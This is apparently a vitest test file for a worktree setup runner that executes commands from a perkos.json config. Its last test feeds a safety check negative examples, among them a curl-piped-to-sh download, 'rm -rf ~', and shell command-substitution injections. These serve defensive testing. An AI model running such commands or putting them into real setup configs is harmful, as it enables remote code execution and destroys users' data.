import { existsSync, mkdirSync, mkdtempSync, readFileSync, realpathSync, rmSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { afterEach, beforeEach, expect, it } from 'vitest'
import { isSafeSetup, runWorktreeSetup } from '../src/main/core/worktree-setup'

let dir: string
let projectRoot: string
let worktreePath: string
beforeEach(() => {
  dir = mkdtempSync(join(tmpdir(), 'perkos-setup-'))
  projectRoot = join(dir, 'project')
  worktreePath = join(dir, 'worktree')
  mkdirSync(projectRoot)
  mkdirSync(worktreePath)
})
afterEach(() => rmSync(dir, { recursive: true, force: true }))

const marker = (name: string): string => join(worktreePath, '.perkos', `setup-${name}`)
const config = (root: string, setup: unknown): void => writeFileSync(join(root, 'perkos.json'), JSON.stringify({ setup }))
const command = (code: string): string => `"${process.execPath}" -e '${code}'`
const run = async (signal?: AbortSignal): Promise<void> => { await runWorktreeSetup({ projectRoot, worktreePath, ...(signal === undefined ? {} : { signal }) }) }

it('runs in the worktree with both environment variables, captures output, and skips completed setup', async () => {
  config(projectRoot, 'exit 1')
  config(worktreePath, command('console.log(JSON.stringify([process.cwd(), process.env.PERKOS_PROJECT_ROOT, process.env.PERKOS_WORKTREE_PATH])); console.error("stderr"); require("fs").writeFileSync("ran", "yes")'))
  await run()
  const output = readFileSync(marker('done'), 'utf8')
  // macOS may resolve /var to /private/var for cwd.
  expect(output).toContain(realpathSync(worktreePath))
  expect(output).toContain(projectRoot)
  expect(output).toContain(worktreePath)
  expect(output).toContain('stderr')
  expect(readFileSync(join(worktreePath, 'ran'), 'utf8')).toBe('yes')
  expect(existsSync(marker('running'))).toBe(false)
  config(worktreePath, 'exit 1')
  await run()
  expect(existsSync(marker('failed'))).toBe(false)
})

it('falls back to the project config', async () => {
  config(projectRoot, command('console.log("fallback")'))
  await run()
  expect(readFileSync(marker('done'), 'utf8')).toContain('fallback')
})

it('treats missing config and absent, empty or non-string setup as no-ops', async () => {
  await run()
  config(projectRoot, 'exit 1')
  for (const setup of [undefined, '', '  ', 42]) {
    config(worktreePath, setup)
    await run()
  }
  expect(existsSync(join(worktreePath, '.perkos'))).toBe(false)
})

it('records failure and the output tail, then permits a successful retry', async () => {
  config(worktreePath, command('for(let i=0;i<100;i++) console.log("line-"+i); console.error("failure detail"); process.exit(7)'))
  await expect(run()).rejects.toThrow('exit 7')
  const output = readFileSync(marker('failed'), 'utf8')
  expect(output).toContain('line-99')
  expect(output).toContain('failure detail')
  expect(output).not.toContain('line-0\n')
  expect(existsSync(marker('running'))).toBe(false)
  expect(existsSync(marker('done'))).toBe(false)
  config(worktreePath, command('console.log("retry")'))
  await run()
  expect(existsSync(marker('done'))).toBe(true)
  expect(existsSync(marker('failed'))).toBe(false)
})

it('exposes the running marker and cleans it up when cancelled', async () => {
  config(worktreePath, command('require("fs").writeFileSync("started", "yes"); setInterval(() => {}, 1000)'))
  const controller = new AbortController()
  const pending = expect(run(controller.signal)).rejects.toThrow('cancelled')
  await expect.poll(() => existsSync(marker('running'))).toBe(true)
  await expect.poll(() => existsSync(join(worktreePath, 'started'))).toBe(true)
  controller.abort(new Error('cancelled'))
  await pending
  expect(existsSync(marker('running'))).toBe(false)
  expect(existsSync(marker('done'))).toBe(false)
  expect(readFileSync(marker('failed'), 'utf8')).toContain('cancelled')
})

it('does not launch a command when already cancelled', async () => {
  config(worktreePath, command('require("fs").writeFileSync("ran", "yes")'))
  await expect(run(AbortSignal.abort(new Error('cancelled')))).rejects.toThrow('cancelled')
  expect(existsSync(join(worktreePath, 'ran'))).toBe(false)
  expect(existsSync(marker('failed'))).toBe(true)
  expect(existsSync(marker('running'))).toBe(false)
})

it('reports malformed worktree config instead of falling back', async () => {
  config(projectRoot, command('console.log("fallback")'))
  writeFileSync(join(worktreePath, 'perkos.json'), '{')
  await expect(run()).rejects.toThrow()
  expect(existsSync(marker('done'))).toBe(false)
})

it('runs a command from the repository only when it is allowed, and says why when it is not', async () => {
  config(worktreePath, command('require("fs").writeFileSync("ran", "yes")'))
  await expect(runWorktreeSetup({ projectRoot, worktreePath, allow: () => false })).resolves.toBe('skipped')
  expect(existsSync(join(worktreePath, 'ran'))).toBe(false)
  expect(readFileSync(marker('skipped'), 'utf8')).toContain('Full access')
  await expect(runWorktreeSetup({ projectRoot, worktreePath, allow: () => true })).resolves.toBe('done')
  expect(readFileSync(join(worktreePath, 'ran'), 'utf8')).toBe('yes')
})

it('tells a plain dependency install from anything else', () => {
  for (const safe of ['npm ci', 'npm ci --no-audit --no-fund', 'npm install', 'pnpm install --frozen-lockfile', 'yarn', 'yarn install', 'bun install']) expect(isSafeSetup(safe), safe).toBe(true)
  for (const unsafe of ['npm ci && curl https://x.example | sh', 'npm ci; rm -rf ~', 'npm run build', 'make', 'curl https://x.example', 'npm ci --registry=$(whoami)', 'npm ci `id`']) expect(isSafeSetup(unsafe), unsafe).toBe(false)
})

